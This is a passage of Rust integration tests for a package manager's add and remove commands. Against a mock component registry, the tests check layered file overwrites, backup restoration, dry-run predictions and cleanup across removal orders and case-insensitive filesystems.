    *a_files.lock().unwrap() =
        json!([{ "path": "ui/a-only.tsx", "type": "registry:ui", "content": "// A\n" }]);
    *b_files.lock().unwrap() =
        json!([{ "path": "ui/b-only.tsx", "type": "registry:ui", "content": "// B\n" }]);
    *c_files.lock().unwrap() =
        json!([{ "path": "ui/c-only.tsx", "type": "registry:ui", "content": "// C\n" }]);
    lpm(&p5)
        .args([
            "add",
            "@t/a",
            "@t/b",
            "@t/c",
            "--yes",
            "--no-install-deps",
            "--no-skills",
        ])
        .assert()
        .success();
    assert!(
        !p5.file_exists("src/components/ui/shared.tsx"),
        "batch drop of Create(X)->Overwrite(Y)->Overwrite(X) must delete shared.tsx"
    );
}

#[tokio::test]
async fn dry_run_three_layer_batch_drop_and_multi_stale_same_backup_remove_and_convergence() {
    let shadcn_server = MockServer::start().await;
    let drop_all = std::sync::Arc::new(std::sync::atomic::AtomicBool::new(false));
    let b_to_x = std::sync::Arc::new(std::sync::atomic::AtomicBool::new(false));
    for (name, content) in [("a", "// X\n"), ("b", "// Y\n"), ("c", "// Z\n")] {
        let d = drop_all.clone();
        let bx = b_to_x.clone();
        let n = name.to_string();
        let c = content.to_string();
        Mock::given(method("GET"))
            .and(path(format!("/r/{name}.json")))
            .respond_with(move |_req: &wiremock::Request| {
                let files = if n == "b" && bx.load(std::sync::atomic::Ordering::SeqCst) {
                    json!([{ "path": "ui/shared.tsx", "type": "registry:ui", "content": "// X\n" }])
                } else if d.load(std::sync::atomic::Ordering::SeqCst) {
                    json!([{ "path": format!("ui/{n}-only.tsx"), "type": "registry:ui", "content": "// only\n" }])
                } else {
                    json!([{ "path": "ui/shared.tsx", "type": "registry:ui", "content": c }])
                };
                ResponseTemplate::new(200).set_body_json(json!({
                    "name": n,
                    "type": "registry:ui",
                    "files": files
                }))
            })
            .mount(&shadcn_server)
            .await;
    }

    // 1. 3-layer batch drop dry-run reports "restore" (not "preserve").
    let p1 = TempProject::empty(r#"{"name":"app","version":"1.0.0"}"#);
    write_shadcn_project_configs(
        &p1,
        json!({ "@t": format!("{}/r/{{name}}.json", shadcn_server.uri()) }),
    );
    p1.write_file("src/components/ui/shared.tsx", "// U\n");
    for pkg in ["@t/a", "@t/b", "@t/c"] {
        lpm(&p1)
            .args([
                "add",
                pkg,
                "--force",
                "--yes",
                "--no-install-deps",
                "--no-skills",
            ])
            .assert()
            .success();
    }
    drop_all.store(true, std::sync::atomic::Ordering::SeqCst);
    let dry = lpm(&p1)
        .args([
            "add",
            "@t/a",
            "@t/b",
            "@t/c",
            "--dry-run",
            "--json",
            "--yes",
            "--no-install-deps",
            "--no-skills",
        ])
        .output()
        .unwrap();
    assert!(dry.status.success());
    let dry_str = String::from_utf8_lossy(&dry.stdout);
    assert!(
        dry_str.contains("\"restore\""),
        "3-layer batch drop dry-run must predict restore: {dry_str}"
    );
    assert!(
        !dry_str.contains("\"preserve\""),
        "3-layer batch drop dry-run must not predict preserve: {dry_str}"
    );

    // 2. Three same-backup Overwrite owners unwind cleanly after top owner restores U.
    drop_all.store(false, std::sync::atomic::Ordering::SeqCst);
    let p2 = TempProject::empty(r#"{"name":"app","version":"1.0.0"}"#);
    write_shadcn_project_configs(
        &p2,
        json!({ "@t": format!("{}/r/{{name}}.json", shadcn_server.uri()) }),
    );
    p2.write_file("src/components/ui/shared.tsx", "// U\n");
    lpm(&p2)
        .args([
            "add",
            "@t/a",
            "--force",
            "--yes",
            "--no-install-deps",
            "--no-skills",
        ])
        .assert()
        .success();
    p2.write_file("src/components/ui/shared.tsx", "// U\n");
    lpm(&p2)
        .args([
            "add",
            "@t/b",
            "--force",
            "--yes",
            "--no-install-deps",
            "--no-skills",
        ])
        .assert()
        .success();
    p2.write_file("src/components/ui/shared.tsx", "// U\n");
    lpm(&p2)
        .args([
            "add",
            "@t/c",
            "--force",
            "--yes",
            "--no-install-deps",
            "--no-skills",
        ])
        .assert()
        .success();
    for pkg in ["@t/c", "@t/a", "@t/b"] {
        lpm(&p2).args(["remove", pkg]).assert().success();
    }
    assert_eq!(p2.read_file("src/components/ui/shared.tsx"), "// U\n");
    assert!(!p2.file_exists("lpm-sources.json"));

    // 3. Simultaneous in-graph Create(X) drop + Overwrite(Y, bak=X) converging to X.
    let p3 = TempProject::empty(r#"{"name":"app","version":"1.0.0"}"#);
    write_shadcn_project_configs(
        &p3,
        json!({ "@t": format!("{}/r/{{name}}.json", shadcn_server.uri()) }),
    );
    lpm(&p3)
        .args(["add", "@t/a", "--yes", "--no-install-deps", "--no-skills"])
        .assert()
        .success();
    lpm(&p3)
        .args([
            "add",
            "@t/b",
            "--force",
            "--yes",
            "--no-install-deps",
            "--no-skills",
        ])
        .assert()
        .success();
    drop_all.store(true, std::sync::atomic::Ordering::SeqCst);
    b_to_x.store(true, std::sync::atomic::Ordering::SeqCst);
    lpm(&p3)
        .args([
            "add",
            "@t/a",
            "@t/b",
            "--yes",
            "--no-install-deps",
            "--no-skills",
        ])
        .assert()
        .success();
    lpm(&p3).args(["remove", "@t/a"]).assert().success();
    lpm(&p3).args(["remove", "@t/b"]).assert().success();
    assert!(
        !p3.file_exists("src/components/ui/shared.tsx"),
        "simultaneous Create drop + Overwrite convergence must delete shared.tsx"
    );
}

#[tokio::test]
async fn layered_repeated_digest_cycles_and_forced_lower_layer_updates_preserve_user_original() {
    use std::collections::HashMap;
    use std::sync::{Arc, Mutex};

    let shadcn_server = MockServer::start().await;
    // Map item_name -> Option<(file_path, content)> for `shared` file.
    type SharedItemMap = Arc<Mutex<HashMap<String, Option<(String, String)>>>>;
    let items: SharedItemMap = Arc::new(Mutex::new(HashMap::new()));
    let items_clone = items.clone();
    Mock::given(method("GET"))
        .and(wiremock::matchers::path_regex(r"^/r/[a-z0-9_-]+\.json$"))
        .respond_with(move |req: &wiremock::Request| {
            let name = req
                .url
                .path()
                .trim_start_matches("/r/")
                .trim_end_matches(".json")
                .to_string();
            let mut files = vec![json!({
                "path": format!("ui/{name}-only.tsx"),
                "type": "registry:ui",
                "content": format!("// {name}\n")
            })];
            if let Some(Some((fp, content))) = items_clone.lock().unwrap().get(&name) {
                files.push(json!({
                    "path": fp,
                    "type": "registry:ui",
                    "content": content
                }));
            }
            ResponseTemplate::new(200).set_body_json(json!({
                "name": name,
                "type": "registry:ui",
                "files": files
            }))
        })
        .mount(&shadcn_server)
        .await;

    let set_item = |name: &str, content: Option<&str>| {
        items.lock().unwrap().insert(
            name.to_string(),
            content.map(|c| ("ui/shared.tsx".to_string(), c.to_string())),
        );
    };
    let assert_clean_backups = |project: &TempProject| {
        let bak_dir = project.path().join(".lpm/added-source-backups");
        if bak_dir.is_dir() {
            let entries: Vec<_> = std::fs::read_dir(&bak_dir).unwrap().collect();
            assert!(
                entries.is_empty(),
                "backup directory must be empty after full removal, found {entries:?}"
            );
        }
    };

    // 1. Batch drop of U -> A(X) -> B(U) + C(Create, U) restores U cleanly,
    //    and dropping A+C while B updates to W preserves U until B is removed.
    for drop_b in [true, false] {
        let project = TempProject::empty(r#"{"name":"app","version":"1.0.0"}"#);
        write_shadcn_project_configs(
            &project,
            json!({ "@t": format!("{}/r/{{name}}.json", shadcn_server.uri()) }),
        );
        project.write_file("src/components/ui/shared.tsx", "// U\n");
        set_item("a", Some("// X\n"));
        set_item("b", Some("// U\n"));
        set_item("c", Some("// U\n"));
        lpm(&project)
            .args([
                "add",
                "@t/a",
                "--force",
                "--yes",
                "--no-install-deps",
                "--no-skills",
            ])
            .assert()
            .success();
        lpm(&project)
            .args([
                "add",
                "@t/b",
                "--force",
                "--yes",
                "--no-install-deps",
                "--no-skills",
            ])
            .assert()
            .success();
        lpm(&project)
            .args(["add", "@t/c", "--yes", "--no-install-deps", "--no-skills"])
            .assert()
            .success();

        set_item("a", None);
        set_item("c", None);
        set_item("b", if drop_b { None } else { Some("// W\n") });
        lpm(&project)
            .args([
                "add",
                "@t/a",
                "@t/b",
                "@t/c",
                "--yes",
                "--no-install-deps",
                "--no-skills",
            ])
            .assert()
            .success();
        for pkg in ["@t/a", "@t/b", "@t/c"] {
            lpm(&project).args(["remove", pkg]).assert().success();
        }
        assert_eq!(
            project.read_file("src/components/ui/shared.tsx"),
            "// U\n",
            "user original U must be restored (drop_b={drop_b})"
        );
        assert!(!project.file_exists("lpm-sources.json"));
        assert_clean_backups(&project);
    }

    // 2. Forced convergence of buried layer onto U: U -> A(Y) -> B(U), then A --force (U).
    for order in [["@t/a", "@t/b"], ["@t/b", "@t/a"]] {
        let project = TempProject::empty(r#"{"name":"app","version":"1.0.0"}"#);
        write_shadcn_project_configs(
            &project,
            json!({ "@t": format!("{}/r/{{name}}.json", shadcn_server.uri()) }),
        );
        project.write_file("src/components/ui/shared.tsx", "// U\n");
        set_item("a", Some("// Y\n"));
        set_item("b", Some("// U\n"));
        lpm(&project)
            .args([
                "add",
                "@t/a",
                "--force",
                "--yes",
                "--no-install-deps",
                "--no-skills",
            ])
            .assert()
            .success();
        lpm(&project)
            .args([
                "add",
                "@t/b",
                "--force",
                "--yes",
                "--no-install-deps",
                "--no-skills",
            ])
            .assert()
            .success();
        set_item("a", Some("// U\n"));
        lpm(&project)
            .args([
                "add",
                "@t/a",
                "--force",
                "--yes",
                "--no-install-deps",
                "--no-skills",
            ])
            .assert()
            .success();
        for pkg in order {
            lpm(&project).args(["remove", pkg]).assert().success();
        }
        assert_eq!(
            project.read_file("src/components/ui/shared.tsx"),
            "// U\n",
            "forced convergence must preserve U for remove order {order:?}"
        );
        assert!(!project.file_exists("lpm-sources.json"));
        assert_clean_backups(&project);
    }

    // 3. Lower-layer re-force with Create co-owner at L=1, and 3-layer stack re-force.
    let orders_3 = [
        ["@t/a", "@t/b", "@t/c"],
        ["@t/b", "@t/c", "@t/a"],
        ["@t/c", "@t/a", "@t/b"],
    ];
    for order in orders_3 {
        // Variant a: U -> A(Y) + C(Create, Y) -> B(U), then add A --force (Y).
        let p_co = TempProject::empty(r#"{"name":"app","version":"1.0.0"}"#);
        write_shadcn_project_configs(
            &p_co,
            json!({ "@t": format!("{}/r/{{name}}.json", shadcn_server.uri()) }),
        );
        p_co.write_file("src/components/ui/shared.tsx", "// U\n");
        set_item("a", Some("// Y\n"));
        set_item("c", Some("// Y\n"));
        set_item("b", Some("// U\n"));
        lpm(&p_co)
            .args([
                "add",
                "@t/a",
                "--force",
                "--yes",
                "--no-install-deps",
                "--no-skills",
            ])
            .assert()
            .success();
        lpm(&p_co)
            .args(["add", "@t/c", "--yes", "--no-install-deps", "--no-skills"])
            .assert()
            .success();
        lpm(&p_co)
            .args([
                "add",
                "@t/b",
                "--force",
                "--yes",
                "--no-install-deps",
                "--no-skills",
            ])
            .assert()
            .success();
        lpm(&p_co)
            .args([
                "add",
                "@t/a",
                "--force",
                "--yes",
                "--no-install-deps",
                "--no-skills",
            ])
            .assert()
            .success();
        for pkg in order {
            lpm(&p_co).args(["remove", pkg]).assert().success();
        }
        assert_eq!(p_co.read_file("src/components/ui/shared.tsx"), "// U\n");
        assert!(!p_co.file_exists("lpm-sources.json"));
        assert_clean_backups(&p_co);

        // Variant b: 3-layer U -> B(Z) -> A(Y) -> C(W), then add B --force (Q).
        let p_3l = TempProject::empty(r#"{"name":"app","version":"1.0.0"}"#);
        write_shadcn_project_configs(
            &p_3l,
            json!({ "@t": format!("{}/r/{{name}}.json", shadcn_server.uri()) }),
        );
        p_3l.write_file("src/components/ui/shared.tsx", "// U\n");
        set_item("b", Some("// Z\n"));
        set_item("a", Some("// Y\n"));
        set_item("c", Some("// W\n"));
        for pkg in ["@t/b", "@t/a", "@t/c"] {
            lpm(&p_3l)
                .args([
                    "add",
                    pkg,
                    "--force",
                    "--yes",
                    "--no-install-deps",
                    "--no-skills",
                ])
                .assert()
                .success();
        }
        set_item("b", Some("// Q\n"));
        lpm(&p_3l)
            .args([
                "add",
                "@t/b",
                "--force",
                "--yes",
                "--no-install-deps",
                "--no-skills",
            ])
            .assert()
            .success();
        for pkg in order {
            lpm(&p_3l).args(["remove", pkg]).assert().success();
        }
        assert_eq!(p_3l.read_file("src/components/ui/shared.tsx"), "// U\n");
        assert!(!p_3l.file_exists("lpm-sources.json"));
        assert_clean_backups(&p_3l);
    }

    // 4. Simultaneous lower-layer re-force + upper-layer drop: U -> A(X) -> C(Y),
    //    then `add @t/a @t/c --force` where C drops and A re-forces X.
    {
        let project = TempProject::empty(r#"{"name":"app","version":"1.0.0"}"#);
        write_shadcn_project_configs(
            &project,
            json!({ "@t": format!("{}/r/{{name}}.json", shadcn_server.uri()) }),
        );
        project.write_file("src/components/ui/shared.tsx", "// U\n");
        set_item("a", Some("// X\n"));
        set_item("c", Some("// Y\n"));
        for pkg in ["@t/a", "@t/c"] {
            lpm(&project)
                .args([
                    "add",
                    pkg,
                    "--force",
                    "--yes",
                    "--no-install-deps",
                    "--no-skills",
                ])
                .assert()
                .success();
        }
        set_item("c", None);
        lpm(&project)
            .args([
                "add",
                "@t/a",
                "@t/c",
                "--force",
                "--yes",
                "--no-install-deps",
                "--no-skills",
            ])
            .assert()
            .success();
        lpm(&project).args(["remove", "@t/a"]).assert().success();
        lpm(&project).args(["remove", "@t/c"]).assert().success();
        assert_eq!(project.read_file("src/components/ui/shared.tsx"), "// U\n");
        assert!(!project.file_exists("lpm-sources.json"));
        assert_clean_backups(&project);
    }

    // 5. 3-layer repeated-digest stack: U -> A(X) -> B(Y) -> C(X):
    //    (a) buried A non-force update to Z is refused (does NOT overwrite C);
    //    (b) live top C managed update to U does NOT mutate buried A;
    //    (c) 3-cycle U -> A(X) -> B(Y) -> C(U) removes cleanly in any order.
    {
        let project = TempProject::empty(r#"{"name":"app","version":"1.0.0"}"#);
        write_shadcn_project_configs(
            &project,
            json!({ "@t": format!("{}/r/{{name}}.json", shadcn_server.uri()) }),
        );
        project.write_file("src/components/ui/shared.tsx", "// U\n");
        set_item("a", Some("// X\n"));
        set_item("b", Some("// Y\n"));
        set_item("c", Some("// X\n"));
        for pkg in ["@t/a", "@t/b", "@t/c"] {
            lpm(&project)
                .args([
                    "add",
                    pkg,
                    "--force",
                    "--yes",
                    "--no-install-deps",
                    "--no-skills",
                ])
                .assert()
                .success();
        }
        set_item("a", Some("// Z\n"));
        lpm(&project)
            .args(["add", "@t/a", "--yes", "--no-install-deps", "--no-skills"])
            .assert()
            .success();
        assert_eq!(
            project.read_file("src/components/ui/shared.tsx"),
            "// X\n",
            "buried bottom layer A must NOT silently overwrite top layer C without --force"
        );
        set_item("c", Some("// U\n"));
        lpm(&project)
            .args(["add", "@t/c", "--yes", "--no-install-deps", "--no-skills"])
            .assert()
            .success();
        assert_eq!(project.read_file("src/components/ui/shared.tsx"), "// U\n");
        for pkg in ["@t/c", "@t/b", "@t/a"] {
            lpm(&project).args(["remove", pkg]).assert().success();
        }
        assert_eq!(project.read_file("src/components/ui/shared.tsx"), "// U\n");
        assert!(!project.file_exists("lpm-sources.json"));
        assert_clean_backups(&project);
    }

    // 6. Same-digest top layer above Create(X): (no U) -> A(X) -> C --force (Z) -> B --force (X)
    //    must delete shared.tsx in all removal orders.
    for order in [
        ["@t/c", "@t/b", "@t/a"],
        ["@t/a", "@t/c", "@t/b"],
        ["@t/b", "@t/a", "@t/c"],
    ] {
        let project = TempProject::empty(r#"{"name":"app","version":"1.0.0"}"#);
        write_shadcn_project_configs(
            &project,
            json!({ "@t": format!("{}/r/{{name}}.json", shadcn_server.uri()) }),
        );
        set_item("a", Some("// X\n"));
        set_item("c", Some("// Z\n"));
        set_item("b", Some("// X\n"));
        lpm(&project)
            .args(["add", "@t/a", "--yes", "--no-install-deps", "--no-skills"])
            .assert()
            .success();
        lpm(&project)
            .args([
                "add",
                "@t/c",
                "--force",
                "--yes",
                "--no-install-deps",
                "--no-skills",
            ])
            .assert()
            .success();
        lpm(&project)
            .args([
                "add",
                "@t/b",
                "--force",
                "--yes",
                "--no-install-deps",
                "--no-skills",
            ])
            .assert()
            .success();
        for pkg in order {
            lpm(&project).args(["remove", pkg]).assert().success();
        }
        assert!(
            !project.file_exists("src/components/ui/shared.tsx"),
            "package-created file must be deleted for order {order:?}"
        );
        assert!(!project.file_exists("lpm-sources.json"));
        assert_clean_backups(&project);
    }

    // 7. Same-origin direct URL update on 3-layer stack U -> A(U) -> B(Y) -> C(U)
    //    must refresh top C(L=3), never buried A(L=1).
    {
        let project = TempProject::empty(r#"{"name":"app","version":"1.0.0"}"#);
        write_shadcn_project_configs(
            &project,
            json!({ "@t": format!("{}/r/{{name}}.json", shadcn_server.uri()) }),
        );
        project.write_file("src/components/ui/shared.tsx", "// U\n");
        set_item("a", Some("// U\n"));
        set_item("b", Some("// Y\n"));
        set_item("c", Some("// U\n"));
        for pkg in ["@t/a", "@t/b", "@t/c"] {
            lpm(&project)
                .args([
                    "add",
                    pkg,
                    "--force",
                    "--yes",
                    "--no-install-deps",
                    "--no-skills",
                ])
                .assert()
                .success();
        }
        set_item("c", Some("// Z\n"));
        let c_url = format!("{}/r/c.json", shadcn_server.uri());
        lpm(&project)
            .args(["add", &c_url, "--yes", "--no-install-deps", "--no-skills"])
            .assert()
            .success();
        for pkg in ["@t/c", &c_url, "@t/b", "@t/a"] {
            lpm(&project).args(["remove", pkg]).assert().success();
        }
        assert_eq!(project.read_file("src/components/ui/shared.tsx"), "// U\n");
        assert!(!project.file_exists("lpm-sources.json"));
        assert_clean_backups(&project);
    }
}

#[tokio::test]
async fn cascading_remove_coalesces_overlapping_layers_and_handles_case_aliases_and_batch_dirs() {
    use std::sync::Arc;
    use std::sync::atomic::{AtomicUsize, Ordering};

    let shadcn_server = MockServer::start().await;
    let phase = Arc::new(AtomicUsize::new(1));

    let p_a = phase.clone();
    Mock::given(method("GET"))
        .and(path("/r/a.json"))
        .respond_with(move |_: &wiremock::Request| {
            let mut files =
                vec![json!({ "path": "ui/a.tsx", "type": "registry:ui", "content": "// A\n" })];
            if p_a.load(Ordering::SeqCst) >= 2 {
                files.push(json!({
                    "path": "ui/shared.tsx",
                    "type": "registry:ui",
                    "content": "// Y\n"
                }));
            }
            ResponseTemplate::new(200).set_body_json(json!({
                "name": "a",
                "type": "registry:ui",
                "files": files
            }))
        })
        .mount(&shadcn_server)
        .await;
    Mock::given(method("GET"))
        .and(path("/r/b.json"))
        .respond_with(ResponseTemplate::new(200).set_body_json(json!({
            "name": "b",
            "type": "registry:ui",
            "files": [
                { "path": "ui/b.tsx", "type": "registry:ui", "content": "// B\n" },
                { "path": "ui/shared.tsx", "type": "registry:ui", "content": "// X\n" }
            ]
        })))
        .mount(&shadcn_server)
        .await;
    Mock::given(method("GET"))
        .and(path("/r/top.json"))
        .respond_with(ResponseTemplate::new(200).set_body_json(json!({
            "name": "top",
            "type": "registry:ui",
            "registryDependencies": ["@t/a", "@t/b"],
            "files": [{ "path": "ui/top.tsx", "type": "registry:ui", "content": "// TOP\n" }]
        })))
        .mount(&shadcn_server)
        .await;
    Mock::given(method("GET"))
        .and(path("/r/wrap.json"))
        .respond_with(ResponseTemplate::new(200).set_body_json(json!({
            "name": "wrap",
            "type": "registry:ui",
            "registryDependencies": ["@t/a"],
            "files": [{ "path": "ui/wrap.tsx", "type": "registry:ui", "content": "// WRAP\n" }]
        })))
        .mount(&shadcn_server)
        .await;

    // 1. Cascading `lpm remove @t/top` coalesces overlapping Overwrite -> Create
    //    AND Overwrite -> Overwrite transitive layers without failing.
    for with_user_original in [false, true] {
        phase.store(1, Ordering::SeqCst);
        let project = TempProject::empty(r#"{"name":"app","version":"1.0.0"}"#);
        write_shadcn_project_configs(
            &project,
            json!({ "@t": format!("{}/r/{{name}}.json", shadcn_server.uri()) }),
        );
        if with_user_original {
            project.write_file("src/components/ui/shared.tsx", "// USER_ORIG\n");
        }
        let mut add_top = vec!["add", "@t/top", "--yes", "--no-install-deps", "--no-skills"];
        if with_user_original {
            add_top.push("--force");
        }
        lpm(&project).args(&add_top).assert().success();
        phase.store(2, Ordering::SeqCst);
        lpm(&project)
            .args([
                "add",
                "@t/wrap",
                "--force",
                "--yes",
                "--no-install-deps",
                "--no-skills",
            ])
            .assert()
            .success();
        lpm(&project).args(["remove", "@t/wrap"]).assert().success();
        // Now `@t/top` owns transitive `@t/a` (L=2, Overwrite Y over X) and `@t/b` (L=1, Create X or Overwrite X over U).
        lpm(&project).args(["remove", "@t/top"]).assert().success();
        assert!(!project.file_exists("lpm-sources.json"));
        if with_user_original {
            assert_eq!(
                project.read_file("src/components/ui/shared.tsx"),
                "// USER_ORIG\n"
            );
        } else {
            assert!(!project.file_exists("src/components/ui/shared.tsx"));
        }
    }

    // 2. Batch-stale inherited created-directory ownership persists when winner
    //    preserves a user-modified file, so later removal still prunes the dir.
    let drop_dir_items = Arc::new(AtomicUsize::new(0));
    let dd1 = drop_dir_items.clone();
    Mock::given(method("GET"))
        .and(path("/r/dir-a.json"))
        .respond_with(move |_: &wiremock::Request| {
            let mut files = vec![json!({
                "path": "ui/dir-a-only.tsx",
                "type": "registry:ui",
                "content": "// DA\n"
            })];
            if dd1.load(Ordering::SeqCst) == 0 {
                files.push(json!({
                    "path": "ui/nested-owned/file.tsx",
                    "type": "registry:ui",
                    "content": "// D1\n"
                }));
            }
            ResponseTemplate::new(200).set_body_json(json!({
                "name": "dir-a",
                "type": "registry:ui",
                "files": files
            }))
        })
        .mount(&shadcn_server)
        .await;
    let dd2 = drop_dir_items.clone();
    Mock::given(method("GET"))
        .and(path("/r/dir-b.json"))
        .respond_with(move |_: &wiremock::Request| {
            let mut files = vec![json!({
                "path": "ui/dir-b-only.tsx",
                "type": "registry:ui",
                "content": "// DB\n"
            })];
            if dd2.load(Ordering::SeqCst) == 0 {
                files.push(json!({
                    "path": "ui/nested-owned/file.tsx",
                    "type": "registry:ui",
                    "content": "// D2\n"
                }));
            }
            ResponseTemplate::new(200).set_body_json(json!({
                "name": "dir-b",
                "type": "registry:ui",
                "files": files
            }))
        })
        .mount(&shadcn_server)
        .await;

    let p_dir = TempProject::empty(r#"{"name":"app","version":"1.0.0"}"#);
    write_shadcn_project_configs(
        &p_dir,
        json!({ "@t": format!("{}/r/{{name}}.json", shadcn_server.uri()) }),
    );
    lpm(&p_dir)
        .args([
            "add",
            "@t/dir-a",
            "--yes",
            "--no-install-deps",
            "--no-skills",
        ])
        .assert()
        .success();
    lpm(&p_dir)
        .args([
            "add",
            "@t/dir-b",
            "--force",
            "--yes",
            "--no-install-deps",
            "--no-skills",
        ])
        .assert()
        .success();
    // User edits the nested file so the batch-stale winner (`@t/dir-b`) preserves it.
    p_dir.write_file("src/components/ui/nested-owned/file.tsx", "// USER_EDIT\n");
    drop_dir_items.store(1, Ordering::SeqCst);
    lpm(&p_dir)
        .args([
            "add",
            "@t/dir-a",
            "@t/dir-b",
            "--yes",
            "--no-install-deps",
            "--no-skills",
        ])
        .assert()
        .success();
    // User reverts back to `@t/dir-b`'s installed bytes and removes `@t/dir-b`;
    // inherited directory ownership from `@t/dir-a` must prune `nested-owned`.
    p_dir.write_file("src/components/ui/nested-owned/file.tsx", "// D2\n");
    lpm(&p_dir).args(["remove", "@t/dir-a"]).assert().success();
    lpm(&p_dir).args(["remove", "@t/dir-b"]).assert().success();
    assert!(
        !p_dir.path().join("src/components/ui/nested-owned").exists(),
        "empty nested-owned directory must be pruned after inherited ownership survives preserve"
    );

    // 3. Case-alias co-ownership removal and lower-layer re-link case-rename on
    //    case-insensitive filesystems (macOS APFS / Windows NTFS).
    let case_probe_dir = TempProject::empty(r#"{"name":"app","version":"1.0.0"}"#);
    case_probe_dir.write_file("case_probe.txt", "x");
    let is_case_insensitive = case_probe_dir.path().join("CASE_PROBE.TXT").exists();
    if is_case_insensitive {
        let case_phase = Arc::new(AtomicUsize::new(1));
        let cp1 = case_phase.clone();
        Mock::given(method("GET"))
            .and(path("/r/case-a.json"))
            .respond_with(move |_: &wiremock::Request| {
                let (fp, content) = if cp1.load(Ordering::SeqCst) == 1 {
                    ("ui/button.tsx", "// X\n")
                } else {
                    ("ui/Button.tsx", "// Z\n")
                };
                ResponseTemplate::new(200).set_body_json(json!({
                    "name": "case-a",
                    "type": "registry:ui",
                    "files": [
                        { "path": "ui/case-a-only.tsx", "type": "registry:ui", "content": "// CA\n" },
                        { "path": fp, "type": "registry:ui", "content": content }
                    ]
                }))
            })
            .mount(&shadcn_server)
            .await;
        Mock::given(method("GET"))
            .and(path("/r/case-b.json"))
            .respond_with(ResponseTemplate::new(200).set_body_json(json!({
                "name": "case-b",
                "type": "registry:ui",
                "files": [
                    { "path": "ui/case-b-only.tsx", "type": "registry:ui", "content": "// CB\n" },
                    { "path": "ui/Button.tsx", "type": "registry:ui", "content": "// Y\n" }
                ]
            })))
            .mount(&shadcn_server)
            .await;

        let p_case = TempProject::empty(r#"{"name":"app","version":"1.0.0"}"#);
        write_shadcn_project_configs(
            &p_case,
            json!({ "@t": format!("{}/r/{{name}}.json", shadcn_server.uri()) }),
        );
        p_case.write_file("src/components/ui/button.tsx", "// U\n");
        lpm(&p_case)
            .args([
                "add",
                "@t/case-a",
                "--force",
                "--yes",
                "--no-install-deps",
                "--no-skills",
            ])
            .assert()
            .success();
        lpm(&p_case)
            .args([
                "add",
                "@t/case-b",
                "--force",
                "--yes",
                "--no-install-deps",
                "--no-skills",
            ])
            .assert()
            .success();
        // Lower-layer re-link + case rename (`button.tsx` -> `Button.tsx`) must
        // NOT leave a ghost `button.tsx` entry in `@t/case-a`.
        case_phase.store(2, Ordering::SeqCst);
        lpm(&p_case)
            .args([
                "add",
                "@t/case-a",
                "--force",
                "--yes",
                "--no-install-deps",
                "--no-skills",
            ])
            .assert()
            .success();
        let state: serde_json::Value =
            serde_json::from_str(&p_case.read_file("lpm-sources.json")).unwrap();
        let a_files = state["packages"]["@t/case-a"]["files"].as_object().unwrap();
        assert!(
            !a_files.contains_key("src/components/ui/button.tsx"),
            "lower-layer re-link case rename must not leave ghost button.tsx: {a_files:?}"
        );
        // Removing `@t/case-a` then `@t/case-b` (and also in reverse) unwinds
        // across `Button.tsx`/`button.tsx` aliases and restores `// U\n`.
        lpm(&p_case)
            .args(["remove", "@t/case-a"])
            .assert()
            .success();
        lpm(&p_case)
            .args(["remove", "@t/case-b"])
            .assert()
            .success();
        assert_eq!(p_case.read_file("src/components/ui/Button.tsx"), "// U\n");
        assert!(!p_case.file_exists("lpm-sources.json"));
    }
}

#[tokio::test]
async fn pre_pass2_multi_layer_drop_restores_mutated_backup_and_matches_dry_run() {
    let shadcn_server = MockServer::start().await;
    let a_files = std::sync::Arc::new(std::sync::Mutex::new(
        json!([{ "path": "ui/shared.tsx", "type": "registry:ui", "content": "// X\n" }]),
    ));
    let b_files = std::sync::Arc::new(std::sync::Mutex::new(
        json!([{ "path": "ui/shared.tsx", "type": "registry:ui", "content": "// Y\n" }]),
    ));
    let c_files = std::sync::Arc::new(std::sync::Mutex::new(
        json!([{ "path": "ui/shared.tsx", "type": "registry:ui", "content": "// Z\n" }]),
    ));
    let d_files = std::sync::Arc::new(std::sync::Mutex::new(
        json!([{ "path": "ui/shared.tsx", "type": "registry:ui", "content": "// Z\n" }]),
    ));

    for (name, store) in [
        ("a", a_files.clone()),
        ("b", b_files.clone()),
        ("c", c_files.clone()),
        ("d", d_files.clone()),
    ] {
        Mock::given(method("GET"))
            .and(path(format!("/r/{name}.json")))
            .respond_with(move |_req: &wiremock::Request| {
                ResponseTemplate::new(200).set_body_json(json!({
                    "name": name,
                    "type": "registry:ui",
                    "files": *store.lock().unwrap()
                }))
            })
            .mount(&shadcn_server)
            .await;
    }

    // Part A: U -> A(X, L=1) -> B(Y, L=2) -> C(Z, L=3).
    // Batch update keeps A(X) while B and C both drop shared.tsx.
    // Pre-Pass-2 promotes B's backup(X) onto C, and Pass 2 must restore X (not Y!).
    let p1 = TempProject::empty(r#"{"name":"app","version":"1.0.0"}"#);
    write_shadcn_project_configs(
        &p1,
        json!({ "@t": format!("{}/r/{{name}}.json", shadcn_server.uri()) }),
    );
    p1.write_file("src/components/ui/shared.tsx", "// U\n");
    for pkg in ["@t/a", "@t/b", "@t/c"] {
        lpm(&p1)
            .args([
                "add",
                pkg,
                "--force",
                "--yes",
                "--no-install-deps",
                "--no-skills",
            ])
            .assert()
            .success();
    }
    *b_files.lock().unwrap() =
        json!([{ "path": "ui/b-only.tsx", "type": "registry:ui", "content": "// B\n" }]);
    *c_files.lock().unwrap() =
        json!([{ "path": "ui/c-only.tsx", "type": "registry:ui", "content": "// C\n" }]);

    let dry_out = lpm(&p1)
        .args([
            "add",
            "@t/a",
            "@t/b",
            "@t/c",
            "--dry-run",
            "--json",
            "--yes",
            "--no-install-deps",
            "--no-skills",
        ])
        .output()
        .unwrap();
    assert!(dry_out.status.success());
    let dry_json: serde_json::Value = serde_json::from_slice(&dry_out.stdout).unwrap();
    let c_preview = dry_json["items"]
        .as_array()
        .unwrap()
        .iter()
        .find(|p| p["package"] == "@t/c")
        .unwrap_or_else(|| panic!("missing @t/c preview in dry-run JSON: {dry_json}"));
    assert_eq!(
        c_preview["stale_files"][0]["action"], "restore",
        "dry-run must predict restore for promoted top-layer drop @t/c: {dry_json}"
    );

    lpm(&p1)
        .args([
            "add",
            "@t/a",
            "@t/b",
            "@t/c",
            "--yes",
            "--no-install-deps",
            "--no-skills",
        ])
        .assert()
        .success();
    assert_eq!(
        p1.read_file("src/components/ui/shared.tsx"),
        "// X\n",
        "multi-layer drop must restore A's bytes X rather than stale intermediate Y"
    );
    for pkg in ["@t/b", "@t/c", "@t/a"] {
        lpm(&p1).args(["remove", pkg]).assert().success();
    }
    assert_eq!(p1.read_file("src/components/ui/shared.tsx"), "// U\n");
    assert!(!p1.file_exists("lpm-sources.json"));

    // Part B: co-owned top-layer drop (A(X, L=1) out-of-graph + B(X, L=1) in-graph
